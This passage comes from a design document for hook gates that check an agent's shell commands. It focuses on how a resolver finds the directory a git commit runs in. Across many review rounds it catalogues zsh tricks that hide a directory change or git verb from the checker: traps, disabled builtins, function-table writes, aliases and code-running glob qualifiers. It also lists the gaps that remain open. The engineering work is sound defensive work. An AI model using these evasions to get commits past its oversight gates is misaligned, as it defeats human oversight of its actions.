     B1: the body is not judged by a word check of its own any more. `_lib._trap_moves_shell` skips a leading `--`, then
     runs the body through the SAME resolver the top level uses: `_walk_cwd` into a fresh `_CwdReport`, from a sentinel
     start directory, with the same `_cwd_items` glue (a command substitution joined into the program word), the same
     `_hidden_shell_mover` and `_dynamic_program` reads, the same `eval`/`source`/`emulate ... -c` handling, the same
     group and pipeline confinement and the same `disable`/`enable -n`, function-table and function-definition opacity.
     (`_cwd_items` appends ` && :` when the text ends in `)` or a backtick, so an unclosed trailing substitution still closes.) The trap moves the shell when
     that report is opaque, when any end candidate (or failed-chain candidate) is unresolved (`None`), when the walk met
     a segment it could not tokenize (`CwdReport.unmodelled`) or an unreadable one, or when the end directory set differs
     from the start set. Anything the resolver cannot model therefore comes out as "moves", which marks the whole
     command opaque. Covered this way, each with a test row: `$(echo c)d T`, backtick and double-quoted forms, `$(printf
     "\x63d") T`, `emulate sh -c "\cd T"`, `\cd`, `c''d`, `c\d`, `builtin \cd`, `true; \cd`, `eval $X`, `source f`, and
     the opposite direction, `disable -m c\*`, `disable c\d`, `dis""able -m c\*`, `enable -n cd` (the trap leaves the shell
     where it was, but a later top-level `cd /clean/repo` then runs the external `/usr/bin/cd`). A body that moves nothing
     (`echo hi`, `rm -f "$f"`, `(cd T)`, `cd T | cat`, `git status`) is untouched. An EXIT trap set at the top level runs
     when the shell ends, after every command of the line, so it is exempt; inside a function zsh runs it when the
     function RETURNS, before the next command of the line (zsh 5.9: `zsh -fc "() { trap $'\x63d /usr' EXIT }; pwd"` prints
     `/usr`, as does the named form), so when the command DEFINES a function (`CwdReport.has_function`: a named,
     `function` or anonymous `() { }` one) the exemption is removed and the body is walked (review round 6, B1).
     `_in_command_position` treats the words between `function` and its `{` as a name, so `function f { trap ... EXIT }`
     is read. A top-level `trap $'\x63d T' EXIT; git commit`, and a function's EXIT trap whose body moves nothing
     (`f() { trap 'rm -f x' EXIT; }`), still resolve. `trap - SIG`, `trap -p` and `trap` alone set no body. A
     `TRAPDEBUG() { cd T }` function is caught by the function-definition rule. A trap body is also read as a nested
     command (`_lib.nested_command`, like an `eval` or `bash -c` body), so a `git` verb in it (`trap 'git commit -am x'
     EXIT`, `trap 'git stash' DEBUG`) is surfaced to gates 1, 2, 3, 3b, 4 and 7 and the commit in it is resolved (round 7
     coverage pass; before, `git_segments` returned `[]` for it). The body runs when the trap FIRES, wherever the shell is
     by then (`trap 'git commit -am x' EXIT; cd /o` commits in /o), so its git calls are walked from an unknown directory:
     a commit in a trap body is `unresolvable-commit-cwd` unless it names an absolute `git -C /abs`. The body is walked
     into a separate report, so its own opacity (`disable cd` under a top-level EXIT trap) is judged only by the trap rule
     above. **An opaque trap body makes its own git calls unresolved** (final review B2): when the body's report is opaque
     (an `alias`, a `functions[git]=` write, `disable`, a function definition next to a cd), the body's commits and other
     git calls are walked as unknown even with an absolute `git -C /abs` (`trap 'alias git=true; git -C /abs commit ...'
     EXIT`), because an opaque walk says nothing about what `git` runs; the same body without the opaque construct still
     resolves to `/abs`. `trap -p`, `trap - SIG`, `trap '' SIG` and a trap with no signal set no body.
  4. **A backslash** (#nnnn part a, round 8, B2). `_lib._split_segments` used to read `\` as an ordinary
     character, so `echo \;` split at the `;` and `echo \'` opened a quote that swallowed a real `cd`. zsh reads a
     backslash outside quotes as escaping the next character (`\;`, `\&`, `\(`, `\)`, `\'`, `\"` are arguments, never
     operators or quote openers) and inside double quotes as escaping the next character too; the splitter now appends
     the pair and moves on two characters. A backslash-newline stays a line continuation
     (`_drop_line_continuations`). Effects: `echo \( ; cd T; echo \)` is no phantom subshell, `echo \' && cd T && echo
     \' && git commit` reads the `cd` (resolves to T) instead of treating it as quoted text, `echo \; cd S && git
     commit` no longer takes S as the directory, and `find . -exec rm {} \;` is no longer an unresolvable directory
     (an over-deny gone). `$'...'` is the one place a backslash does NOT simply pair with the next character
     (item 7).
  5. **The `&` of a redirection** (round 8, B3). `_lib._split_segments` read the `&` in `2>&1`, `>&2`, `<&3`, `&>`,
     `&>>` and `>&-` as a background operator, so `2>&1 git stash` split into `2>&1` and `git stash`, and `git 2>&1
     commit` hid its subcommand. The `&` directly after a `>` or `<`, or directly before a `>`, is now part of the
     word. `_scan_git_globals` skips a redirection word (and its target when it is separate), so `git 2>&1 commit` finds
     `commit`. Gates 1, 3, 3b and 7 all build on this reader, so each now sees the leading and mid-argv forms. A real
     `&` (`sleep 1 & ls`) still splits; `echo \>& git stash` splits at the `&` because the `>` is escaped.
  6. **A quote-glued heredoc delimiter** (round 8, B4). `_HEREDOC_OPEN_RE` accepted `<<'E'OF` as the delimiter `E` and
     left `OF` as a stray word, so the walk dropped the body at the wrong line. zsh joins the pieces after quote
     removal (the delimiter is `EOF`). The quoted branch now needs a word boundary after the closing quote
     (whitespace or one of `; & | < > ( )` and a backtick, or the end), so `cat <<'EOF'>out` and `cat <<'EOF'` arm as
     before, and a delimiter the regex cannot read whole arms nothing: the body is then scanned like ordinary
     commands, which can only add segments (fail closed).
  7. **ANSI-C quoting `$'...'`** (round 8, B1 of the round-7 final review). Neither `_lib._split_segments` nor the
     tokenizer modelled it, so in `echo $'\'' && cd T && echo \'` the splitter read `'\'` as a closed quoted run and the
     next `'` as an opener: the real `cd T` (and, in `echo $'\'' && git stash && echo \'`, the real `git stash`, `git
     checkout main`, `git push origin main`, `git add -A`, `gh pr merge 1`) sat inside a phantom quote and gates 1, 2, 3,
     3b, 4 and 7 never saw it. In ANSI-C quoting a backslash escapes the next character, so `\'` does not close the
     string. Now: `_ansi_c_opens` decides whether a `'` opens one (the run of `$` right before the quote must have ODD
     length, because `$$` is the process id; a `\$` is a literal dollar and is not counted), `_ansi_c_end` finds the
     matching close, `_split_segments` keeps the whole string in one word, and `_tokenize` is
     `shlex.split(_decode_ansi_c_strings(seg))`, which decodes the escapes (`\xHH`, `\nnn`, `\uHHHH`, `\n`, `\t`, `\'`
     ...) so `trap $'\x63d T' DEBUG` reads as `trap 'cd T' DEBUG` and is walked as a trap body. `_drop_line_continuations`
     and `_bare_words` keep an ANSI-C string whole too, and `_code_view` treats it like any other quoted string (a
     whitespace-bearing one is the placeholder `Q`, argument text). Fail closed: a string the decoder cannot read (a
     control escape such as `\cd`, a dangling escape) becomes the `$__ANSIC__` placeholder, which reads as an
     expansion, so the walk goes unknown or opaque instead of guessing. Named residuals: an ANSI-C string is not
     re-parsed as shell (no mover is hidden in an argument except through `eval`, `bash -c`, `xargs` or `trap`, which are
     decoded and walked), and an escape the decoder does not model (an unknown one, `\c`, `\M-`, `\C-`, NUL, a byte above
     0x7f) takes the fail-closed path above rather than a guess.
- **A segment the walk cannot read as a program is never skipped, a dynamic program word is an unknown directory, and
  a commit the segmenter reads but the walk did not is unresolved** (#nnnn part a, round 6). Three holes in the
  round-5 fallback, all closed in `_lib._walk_cwd` / `resolve_git_cwd`:
  1. The hidden-mover fallback used to `continue` past the whole segment, which also skipped the segment's own nested
     body and its own git call. Words after a `-c` body are only `$0`/`$1`, so `bash -c 'cd /o && git commit -m x --
     a.py' then cd` (also `env -C /o sh -c '...' do cd` and `sh -c '...' { .`) commits in /o, but the commit never
     reached the report and the no-commit branch returned (session directory, resolved): the unreviewed edit in /o was
     allowed with no log row. The walk now marks the directory unknown AND keeps reading the segment: the body is walked
     from the directory the segment started in (those commits resolve to /o and are reviewed there), and
     `cd /o; git commit -m x -- a.py then cd` is unresolved.
  2. **A program word that holds an expansion is an unknown directory** (`_lib._dynamic_program`). In zsh `X=cd; $X ../o;
     pwd` prints the target. `$X /o`, `${X}`, `"$X"`, `${=X}`, `c$X`, `$(echo cd) /o`, a backtick pair as the program,
     and the same word in command position behind `then`/`do`/`{`/`]]` (`if [[ 1 ]] then $X /o; fi`) make the directory
     unknown (kept as a candidate at a pipeline tail). A word with a literal `/` (`$HOME/bin/tool`) names a path, never
     the builtin `cd`, and is not counted. An expansion in an ARGUMENT (`echo $HOME`, `git commit -m "cost $5"`) is not
     a program word. The cost is low: the contract asks for bare single-line commits, and the remedy is a literal
     program.
  3. **An in-shell `eval` whose text holds an expansion** (`_lib._has_expansion`: a `$` or backtick outside single quotes
     and not backslash-escaped) is an unknown directory (`X='cd /o'; eval $X; git commit`). A single-quoted body
     (`eval 'echo $HOME'`) is literal and is walked as before.
  **Structural invariant** in `resolve_git_cwd`: when `git_segments(command)` reads a `commit` but the walk recorded
  none, the answer is unresolved, so a future skipped-segment path cannot fail open.
- **Directory changers the walk does not model.** The walk is a list of known changers, and zsh has more. It reads `cd`,
  `chdir` (also behind `builtin`, `time`, `noglob` and at the tail of a pipeline; behind `command` it is unresolved); it treats `source FILE`,
  `. FILE`, `emulate ... -c BODY` as moving the shell to an unknowable place (after one the commit is unresolved);
  and a command that DEFINES a function (`function f { ...; }`, `f() { ...; }`, a quoted name `'f'() { ...; }`, the anonymous
  `() { ...; }`, or zsh's `functions` array) and also holds a `cd`, `chdir`, `pushd` or `popd` word in ANY spelling is
  unresolved, because the body runs in the current shell where the function is CALLED, never where it is defined
  (zsh 5.9: `functions[f]='cd /tmp'; f && pwd` prints /tmp, while `f() { cd /o } && pwd` stays put). The splitter hands
  a body's commands to the walk as if they ran in place, so a body move would be read as a real move (a wrong direction:
  the answer would be the target while the shell stays in the session directory). Where the definition and the cd word are looked for matters (round 7, B2): ONLY in text the shell would run as a command.
  A definition is found structurally (`_lib._defines_function`), in the segments the walk reads: an empty `()` pair the
  splitter cut out of unquoted text (`f() {`, `f ( ) {`, `'f'() {`, the anonymous `() {`), or the reserved word `function`
  in command position (also behind `time`, `repeat N` and assignments). The cd word and the table writers below are looked
  for in `_lib._executed_text`: the segments joined back together, each through `_lib._code_view` (quotes and backslashes
  removed, so `\cd`, `c''d` and `c\d` read `cd`; a quoted string that holds whitespace, and an escaped space, become the
  placeholder `Q`, because such a string can only be an ARGUMENT, and shell text it carries runs only through `eval`,
  `bash -c`, `xargs` or `trap`, each of which the walk reads again as a separate command). A literal heredoc body is
  already gone from the segments. So `git commit -m 'fix: resolve_git_cwd() follows cd'`, `-F -` with a `<<'EOF'` body that
  says the same, and a message file written in the same call by `cat > m <<'EOF'` are NOT opaque, while `f() { \cd T }`,
  `f() { c''d T }`, `f() { c\d T }`, `f() \cd T` and `function f { builtin \cd T }` are. The flags live on the shared report
  (`def_seen`, `cd_seen`; `CwdReport.opaque` is their conjunction or any other opaque cause), so a definition in an `eval`
  body and a cd outside it still meet. A definition resolves only when the command holds no cd word anywhere in the text the shell would execute AND the
  function is not named `git` or a launcher word (below): `f() { echo hi }; git commit ...` resolves, while `f() { echo hi };
  cd /o && git commit ...` is opaque (the definition and a cd meet; the walk does not track which function a later cd
  could be). The body of a
  function-table write is a STRING the walk never judges as shell (`'\cd T'`, `"c''d T"`, `$'\x63d T'`, `"${x}d T"`),
  so the walk is opaque on **any write to the `functions` parameter**, keyed on the parameter and not on one assignment
  syntax (round 6, B1; `_lib._FUNCTIONS_ASSIGN_RE`, `_FUNCTIONS_WRITER_WORDS`), whatever the body holds: `functions[`
  anywhere (`functions[f]=...`, `'functions[f]'=...`, `read 'functions[f]'`, `printf -v 'functions[f]'`), `functions=`
  and `functions+=`, a `${...functions...::=...}` or `:=` expansion (`: ${(AA)=functions::=f 'cd T'}`), INCLUDING one
  inside double quotes (`: "${functions[TRAPDEBUG]::=cd T}"`, `echo "${functions[f]::=cd T}" >/dev/null`,
  `[[ -n "${functions[f]::=cd T}" ]] && git commit`; round 8, B2: `_lib._param_expansions` kept double-quoted `${...}` out
  of the executed text, so the regex never saw them; zsh runs the assignment inside double quotes, and
  single-quoted `'${functions[f]::=...}'` stays inert text), the `(e)` and `(P)` parameter flags (`${(e)x}`, `${(P)x}`,
  `"${(e)x}"`: `(e)` evaluates the value as an expansion and `(P)` indirects through a name, so either can build the
  assignment out of text the walk cannot see; any other flag such as `${(k)commands}` or `${(j:,:)x}` is ordinary), and a bare
  `functions` word handed to a builtin that writes a parameter (`set -A functions ...`, `typeset`, `declare`, `local`,
  `export`, `readonly`, `integer`, `float`, `private`, `read`, `vared`, `printf -v`, `print -v`, `for`, `select`,
  `foreach`, `getopts`, `zparseopts`; read per segment after the launcher unwrap). A function DEFINED with a `TRAP<SIG>`
  name (`TRAPDEBUG() {...}`, `function TRAPDEBUG {...}`) is opaque too: it runs with no call at all. So is **a function
  named `git` or a launcher word** (`command`, `builtin`, `exec`, `env`, `sudo`, `nice`, `nohup`, `noglob`, plus
  `nocorrect` and the control words; `_lib._SHADOW_FUNCTION_NAMES`, `_shadowing_function_defined`; round 8, B3), whatever its
  body holds and with or without a cd word: `git() { command git -C T "$@" }; git commit -m x -- a.py` runs the commit
  in T, but the walk would have called the directory the session's, and a shadowed `command` or `env` changes what the
  unwrap of `command git commit` means. `function git {`, `'git'() {` and `env ( ) {` are read the same way; an
  assignment prefix (`FOO=1 git() {`) does not hide the name, and a different name (`gitx() {}`, `f() { echo hi; }`,
  `() { ... }`) is not a shadow. Quoted text that only mentions `git() {` (a `-m` message) is not scanned. `echo functions`,
  `$functions[f]` (a read) and `git commit -m 'add TRAPDEBUG docs'` are not writes. A **`coproc` brace body is opaque**
  (round 6, B3): it runs in a subshell (zsh 5.9: `coproc { cd ../o } && pwd` prints the old directory), but the
  splitter gives its commands to the walk as in-place segments, so `coproc { cd T }`, `coproc {cd T}` and `coproc { cd T; }
  always { : }` would have resolved to T; `coproc cd T` and `coproc ( ... )` are read correctly and still resolve.
  **Taking the `cd` builtin away is opaque** (review round 6, B2): `disable cd` (zsh, any flags) and `enable -n` (bash,
  also `enable -an`) make the walk opaque, because the next `cd /o` then runs the external `/usr/bin/cd` in a child
  process (macOS), the shell stays where it was and `&&` goes on, so `disable cd; cd /o && git commit` ran the commit in
  the session directory while the walk said /o. It is the same family as a function named `cd` and a write to the
  function table; the check reads the program after the launcher unwrap (`builtin disable cd`, `\disable cd`, an
  `eval` or `bash -c` body), and a segment the walk cannot tokenize that holds a `disable` or `enable -n` word is opaque
  too. `echo disable cd`, `git commit -m 'disable cd'` and a plain `enable cd` are untouched. A `disable` or `enable -n` INSIDE a trap body
  makes the trap move the shell (item 3 above): the body is walked by this same code. **A `{ A } always { B }`
  construct is one group for pipe and `&` confinement** (review round 6, B3): the `always` segment remembers the group
  that closed just before it and the second block opens with that group's state, so `{ cd T } always { : } | cat && git
  commit` (a subshell, the commit stays in the session directory) no longer resolves to T. **An `alias NAME=...`
  definition is opaque** (round 7 coverage pass): `alias g='cd T'; eval g; git commit` ran the commit in T (zsh expands an
  alias in `eval` text and on every later line of the same parse unit) while the walk said the session directory; `alias`
  alone, `alias -L`, `echo alias g=x` and a message that mentions it are untouched. **A command substitution that IS the
  command word is a dynamic program, whatever precedes it** (round 7 coverage pass and final review B1): `$(echo cd T) &&
  git commit`, a backtick form, `true && $(...)`, `noglob $(...)`, `x=1 $(...)`, `2>/dev/null $(...)`, `<&0 $(...)`,
  `repeat 1 $(...)`, a case pattern `(x) $(...)`, a glued empty quote `''$(...)`, an empty assignment `x= $(...)`, `x= y=
  $(...)`, `x=1 y= $(...)`, and the split form `x= $(echo cd) T` run whatever the substitution printed. The test is
  inverted from the first attempt (which allowed it only when every earlier word was on an allowlist): `_subst_slot`
  classifies each opener as the command word ("cmd"), a word that leaves the next word in command position ("pre": a
  redirect target, a `repeat` count, an assignment value) or an argument ("arg"), and it is the command word unless a
  real program word precedes it; redirects and their targets, `repeat N`, a case `(pat)`, assignments (empty ones
  included) and prefix or control words are skipped. `_cwd_items` carries the glue and whitespace out of the splitter
  (`_split_segments(..., keep_ws=True)`) and emits a `$__SUBST__` segment for a "cmd" substitution. A substitution that is
  an argument (`echo $(a) $(b)`, `git add $(git ls-files)`, `git -C /s commit -m "$(date)"`) or a non-empty assignment's
  value (`x=$(date)`, `a=$(x) b=$(y)`) is untouched, and `if $(true); then ...` over-denies. **Named residual:** none of
  the shapes found in review; an `x= $(..)` form is handled like any empty assignment. Still unmodelled, named
  here so the list is not read as complete: a function loaded by
  `autoload` (its body is in a file the text does not name), the `AUTO_CD` option
  (a bare directory name as a command), `CDPATH`, `chpwd`/`precmd` hooks, and an alias or function that an rc file or an
  EARLIER Bash call defined (each Bash call is a new shell for the text, but an rc file is not in it).
- **A backslash-newline is dropped before the walk.** zsh removes a backslash-newline pair wherever it stands, even in
  the middle of a word and inside double quotes (`cd \<nl>/o && git commit` is `cd /o && git commit`; `c\<nl>d /o` is
  `cd /o`; `cd /o \<nl>&& git commit` is a `&&` chain), and only single quotes keep it. `_lib._drop_line_continuations`
  does this for the command and for every nested body (`_cwd_items`) before `_split_segments`, which would take the pair
  as a newline and cut the `cd` off from its operand and its `&&`. (#nnnn part a, review round 4: all four forms
  came back resolved to the SESSION repo and a commit in another repo was allowed with no log row.)
- **A segment the walk cannot tokenize is an unknown directory when it holds a mover.** A segment that cannot be
  tokenized (a trailing backslash, an unbalanced quote) used to be skipped unless it mentioned git. When it holds a
  `cd`, `chdir`, `pushd`, `popd`, `eval`, `source` or `.` word and is not confined (not in a subshell, not followed
  by `&` or `|`), the directory afterwards is unknown (at the tail of a pipeline the old one stays a candidate), so a
  later commit is unresolved.
- Redirects (`2>&1`, `> file`) are dropped from a `cd` before its operand is read.
- **`-C` after the subcommand is NOT a directory.** `git commit -C HEAD` and `git log -C 5` carry `-C` as a
  message-reuse or copy-detection option. Only the global options before the subcommand are read, through the
  same `_scan_git_globals()` that gate 1 and 2 use (the old reader took any `-C` in the first git segment, so
  `git commit -C HEAD -- a.py` resolved a path that is not a repo and gates 3, 3b and 4 allowed it unreviewed; B1).
- A commit resolves only when exactly ONE normalized path remains. With no commit in the command the first
  other git segment's directory answers, as before.

**Fail closed.** A commit whose directory the text does not name is denied as `unresolvable-commit-cwd`
(`git_state=False`, so there is no escape hatch; not enforcing logs a would-block row). Recording a review does not clear
it, because the review would be of the wrong tree. There are two kinds of trigger, and they have different remedies
(round 7, B2; the deny text names both):

- **(A) A `cd` the walk cannot place:** a `$VAR`, backtick, glob, brace or `~user` in a `cd`, `env -C`, `sudo -D` or
  `git -C`; bare `cd`, `cd -`, `pushd`, `popd` and a two-operand `cd`; a `cd` inside an `always { }` block; a `cd` that may
  have failed (`cd X; git commit`,
  `||`, a `;` or newline after a failed `&&` chain, also inside `bash -c '...'`, and, an accepted over-deny, a `;` inside a
  compound or group after `cd O &&`: `cd /o && for f in a b; do echo $f; done && git commit` is unresolved, though the
  shell is in /o for certain; a follow-up is tracked); `command cd`; two commits in two directories. Every item is a `cd`
  (or a mover) whose TARGET the text does not name: the code that runs is known, only where it goes is not. **A literal
  `git -C /abs/path commit ...` clears this kind**, because an absolute `-C` replaces every candidate directory.
  Unread in-shell CODE (a dynamic command word, an `eval` with an expansion, `emulate -c`, `source`) is kind B, not A
  (round 8b, B3: that code can run `disable cd`, so a later "clearing" `cd` never runs).
- **(B) A construct the walk cannot model at all** (`CwdReport.opaque` or `unreadable`): a function definition
  (`f() {`, `function f {`, the anonymous `() {`) in a command that also holds a cd word; a function named `git` or a
  launcher word (`command`, `builtin`, `exec`, `env`, `sudo`, `nice`, `nohup`, `noglob`), whatever its body holds; any
  write to the `functions` table (`functions[f]=`, `set -A functions`, `typeset 'functions[f]'`, a double-quoted
  `"${functions[f]::=...}"`, a `${(e)x}` or `${(P)x}` parameter flag) or a function named `TRAP<SIG>`; the same writes to
  every other table zsh reads a word through (`aliases`, `galiases`, `saliases`, their `dis_` twins, `builtins`, `commands`,
  `reswords`, `dis_builtins`, `dis_reswords`, `options`: `aliases[x]='cd T'; eval x`, `set -A aliases ...`, `typeset -g
  'aliases[x]=...'`, `galiases[QQ]='; cd T;'`, `aliases[git]='git -C T'`; one table list, `_ZSH_TABLES`, feeds the text pattern
  and the per-word pattern; round 8b, B4); an `alias NAME=...`
  definition; in-shell code the walk cannot read, run in THIS shell (not in a subshell, a pipeline, `bash -c` or `$( )`): a
  program word that is an expansion, a command substitution, a glob or a brace (`$X /o`, `$(echo cd O) /o`, `$(echo cd O) &&
  git commit`, `c[d] T`, `c?  T`, `c{d,e} T`: a file planted in the directory can make it expand to `cd`; an ARGUMENT or a `[ -f x ]`
  test word is not a command word), an `eval` body with an expansion, an `emulate ... -c` body, and `source` / `.` (round 8b,
  B3); a `trap` whose
  body can move the shell or change what `cd` means (any signal but EXIT at the top level, EXIT inside a function; item 3);
  `disable` / `enable -n`; a `coproc {` body; a segment the walk cannot tokenize that mentions git; **a zsh glob qualifier
  that runs code** (below); an `eval` or `trap` body that runs in THIS shell nested past three levels (round 8, B2: past the
  limit the body is not walked, and it can change what `cd` or `git` means without naming either word, as in `disable -m
  'c*'` or a `trap ... DEBUG` that evals a variable; a body in a subshell `( )`, a `$( )` value, a pipeline or `bash -c`
  cannot change this shell and keeps its answer). **Nothing in the commit call clears this kind, `git -C` included**, since an opaque walk says nothing about the
  directory whatever `-C` names. The only remedy is to split the call: run the commit in a Bash call of its own with none
  of those constructs in it (write the message file in an earlier call, or in the same call with a quoted heredoc: it is
  not scanned). A message or file text that merely mentions `f()` and cd is not a trigger.

**Glob qualifiers that run code (round 8, B1; round 8b).** A zsh glob qualifier `(e:code:)`, `(e{code})`, `(e'code')` or `(+func)` runs
its code in the CURRENT shell while the filename is generated, so `: *(e:'cd T':); git commit` commits in T, and
`: *(e:'git stash':)` runs a git verb no gate could see (the splitter cuts at the `(`). One lexer-level predicate,
`_lib._has_code_qualifier`, reads the class, and every consumer uses it. It is true for:
(1) an UNQUOTED word glued to `(` whose group holds `e` (any delimiter) or `+`, **or any `$`, backtick, quote or backslash** (a
qualifier letter built at run time or quoted: `x=e; : *($x:'cd T':)`, `*($'\145':...)`, `*('e':...)` all run; zsh drops the
quotes). Glue is decided from the word state the lexer holds (`_lib._paren_is_glued`), not from the previous character alone
(round 8c, B1). The `(` is NOT glued when it starts a word, follows `(`, `<` or `|`, is the `(` of `$(`, or follows an OPENING
backtick. It IS glued after a closing backtick (``: *`:`(e:'cd T':)``), after the `>` that closes a numeric range
(`/dev/fd/<->(e:..:)`, `<0-9>(...)`; the range's `<` and `>` belong to the word, while `>(` and `<(` stay process
substitutions), after a `{` that sits inside a word (`/dev/fd/0{(e:..:),}`; a `{` that starts a word, as in `f() {(...)}`, and the
`{` of `${(flags)x}` do not count), after an ESCAPED `$` (`*\$(e:..:)`), and after the pid `$$` (an odd run of unescaped `$`
before the `(` is `$(`, an even run is a parameter and a glued group);
(2) GLOB_SUBST, where the qualifier is in a variable's VALUE and no qualifier stands in the text: an UNQUOTED expansion whose
leading operator run holds a `~`, read by `_lib._expansion_runs_code` the way the lexer reads it (operator characters
`= ^ ~ # +`, an optional parameter-flag group, more operators): `${~x}`, `$~x`, `${=~x}`, `${(@)~x}`, `${(s: :)~x}`,
`${(e)~x}` (round 8c, B2); and the `e` parameter flag itself, `${(e)x}` / `${(@e)x}`, quoted or not, since it evaluates the
VALUE as shell text (a flag argument such as the `e` in `${(s:e:)x}` is not the flag); and `setopt` / `unsetopt` / `set -o`
naming `globsubst` (case and underscores ignored, quotes removed, so `s''etopt` and `GLOB_SUBST` read) or building the option
name at run time, and `emulate sh|ksh|bash` (their modes set the option), and any write to the options table that names
`globsubst` or builds its key at run time (`options[globsubst]=on`, `options+=(globsubst on)`, `options[$k]=on`,
`set -A options ...`, `typeset 'options[globsubst]=on'`, `printf -v options ...`), the option-switching groups only when an
unquoted `$` or backtick follows in the same text (`setopt globsubst; git commit -m x` and `options[xtrace]=on` are not the
class). The value of `x` is never read.
Quoted text (`echo '(e:x:)'`, `echo "*(e:x:)"`), a commit message and a quoted-delimiter heredoc body are text; the scan
looks inside `$( )` and a `<<EOF` body that is code. Four consumers share it: the cwd walk sets `opaque` (kind B above,
so `git -C` does not clear it), in every nested body too; `git_segments` adds the segment
`["git", CODE_QUALIFIER_SENTINEL]` when the command also names git, which gates 1 and 2 deny as `zsh-glob-qualifier-code`;
`outward_action_gate.find_outward` (gate 7) asks for ANY command that holds one, whatever verb it names, because the code
can hold `firebase deploy`, `gcloud run deploy`, `bq rm` or a wrapper (round 8b, B1b). The plain qualifiers (`*(.)`,
`*(N)`, `*(/om[1,3])`) are not the class. Accepted over-deny: the predicate reads the raw group, so `*(m+3)`, `*.(png|jpeg)`
and `@($a|$b)` are denied (gates 1 and 2) or asked about (gate 7); split the call. Remedy: run the glob in a Bash call of
its own.

**Round 9 (B1, B2): escaped expansions in a double-quoted body, and GLOB_SUBST as command-wide state.**
(B1) `_lib._tokenize` now applies the POSIX double-quote rule before `shlex.split` (`_posix_double_quote_escapes`): inside
double quotes a backslash before `$`, a backtick, `"`, `\` or a newline is removed (backslash-newline disappears), so
`bash -c "git stash \${~x}"`, `eval "... \`...\`"`, `trap "..." DEBUG`, `zsh -c`, `sh -c` bodies reach the scans in the form the
inner shell runs them. `shlex` alone only drops a backslash before `"` and `\`, which used to leave the `\$` escaped and hide
`${~x}`, `$~x` and `${(e)x}` from `_expansion_runs_code`. Single-quoted text is untouched. (B2) GLOB_SUBST is shell-global
state, so `_lib._has_code_qualifier` first asks `_text_enables_globsubst` of the RAW text of the whole command (quotes and
backslashes stripped, ANSI-C strings decoded, heredoc bodies dropped, case and underscores ignored). When an enabler appears
ANYWHERE (`globsubst` in `setopt`, `set -o`, `-o glob_subst` / `--globsubst` on `zsh`, `sh`, `bash`, `ksh` or `emulate`;
`emulate sh|ksh|bash`; `setopt` / `unsetopt` with `-m` or a `$` / backtick; `set -o $name`; a write to `options` that builds its
key or value at run time) the scan runs in the GLOB_SUBST class for the entire text (`_qscan(..., forced=True)`), so an
enabler inside a quoted `eval`, `trap` or `emulate -c` body governs an unquoted `$x` outside it, and the other way round. An
internal error in the enabler read counts as an enabler (fail closed). `emulate ... -c BODY` is now a nested body
(`nested_command`): the body is split, tokenized and scanned like an `eval` body (the walk still marks it opaque, kind B),
which also closes `emulate zsh -c 'git stash'`, which gates 1 and 2 used to allow. The predicate also recurses through every
nested body (`eval`, `trap`, `bash -c`, `zsh -c`, `sh -c`, `emulate -c`) to depth 8 (`_QSCAN_MAX_BODY_DEPTH`; past it, and on
any exception, it reads True), because the git verb can live in a variable's value while the nested body names no git.
Accepted over-deny: a message or argument that merely names `globsubst` or `setopt -m` while an unquoted `$` expansion stands
elsewhere in the same command (`git commit -m "no globsubst here"; echo $x`) is read as the class; split the call. Controls
that stay resolved: `ls *(.)`, `echo "\$HOME"`, a commit message with escaped backticks, `grep -o $x file`, and
`setopt extendedglob; echo $x`.

An UNQUOTED heredoc body (`<<EOF`) is still scanned as code, because it can hold live substitutions, so a `name()` in one is
read as a definition: use `<<'EOF'`.
Defence in depth: when the command's own text moved the commit to a directory (a resolved answer that differs from the
session cwd) that is no git repository, the dispatcher denies it with the same reason, because git would fail there
anyway and gates 3, 3b and 4 each ALLOW when they find no repo root. A session cwd that is itself no repo, with
nothing moving it, is left to the gates as before.
`posttooluse_bash.py` reads the same answer and skips the commit-author record (log row
`skip-commit-author`, reason `unresolvable-commit-cwd`) instead of crediting the session with a guessed HEAD.
`check_staged_scope.decision_for_event()` takes the resolved `where` for `merge_in_progress` and the lazy repo-root
lookup; the standalone `check_staged_scope.main()` still reads the session cwd.

**Residuals, not closed here (filed by the orchestrator under #nnnn):** a dynamic program word that is itself `git`
(`X=git; $X commit -m x`) is not surfaced to gates 1 to 4 (the walk marks the directory unknown, but no gate reads it
as a commit); a program word with a literal `/` is never read as a `cd`; `git --git-dir=` / `--work-tree=` and
`GIT_DIR=` / `GIT_WORK_TREE=` prefixes name a repo without a directory change, so they resolve to the cwd; shell
aliases and `CDPATH` (a function or alias that an rc file defines is invisible to the text of the call, and a function
named other than `git` or a launcher word whose body holds no cd word is not tracked); a `cd` inside a loop body that feeds an earlier iteration of the same loop; and an
unquoted `$(` or backtick inside git's OWN argv (`git -C $(pwd) commit`, `git $(echo commit) -m x`) splits the
argv, so gates 1 to 4 never see a git commit there (the resolver handles it, the gates do not reach it).

**Named residuals of the executed-text and trap-body reads (round 7):** a quoted string that holds whitespace is not scanned
for a function definition or a cd word (it is an argument; code in it runs only through `eval`, `bash -c`, `xargs` and
`trap`, which are walked, and `emulate ... -c` (a body the scans read since round 9, though the cwd walk still treats it as opaque, kind B), but NOT through `ssh`, `watch`, `find
-exec sh -c` or a program that evals its own argument, none of which moves THIS shell); a trap body is judged only for
where it leaves the shell (a `git` verb inside a trap body IS surfaced to gates 1 to 4 and 7 since the round 7 coverage
pass); a trap body is subject to the same unmodelled shapes as the top level (`CDPATH`, `autoload`, `AUTO_CD`,
`chpwd`/`precmd`, an alias defined in an rc file, #nnnn, #nnnn); zsh 5.10 adds `${ cmd }` and `${| cmd }`, substitutions that
run in the CURRENT shell (unlike `$( )`): the shell is pinned at 5.9, and an upgrade must re-review `_subst_slot` and
`_param_expansions` before it is trusted;
a `trap` set by an earlier call persists nowhere (each Bash call is a new shell), so only the text of this call is read.

**Two known gaps that exist at HEAD and are tracked separately (not fixed by the walk work):** #nnnn, a command
substitution inside double quotes (`echo "$(git stash)"`, `x="$(git checkout main)"`, `echo "$(git push origin main)"`,
`echo "$(cd T && git commit -m x -- a.py)"`) is never scanned, because the double-quote state of `_split_segments` does
not split on `$(` or a backtick; and #nnnn, a `#` comment is not modelled, so a heredoc opener inside a comment
(`echo hi # <<'EOF'` followed by a line `git stash` and a line `EOF`) arms a literal heredoc that swallows the real
lines, and `git commit -m x -- a  # then cd /o` is denied as unresolved because the comment words are read as words.

### Gate 2c — `land_door_gate`: one door for landing, with the reference-transaction hook as its backstop (OtherApp #nnnn, Phase 4)

**Lives in `land_door_gate.py`**, called by the dispatcher's `_land_door_block()` after gate 2b and before gate 3.
Lever `CSA_NO_LAND_DOOR=1` (read from the hook's own environment); no git-state escape hatch; logs under its own
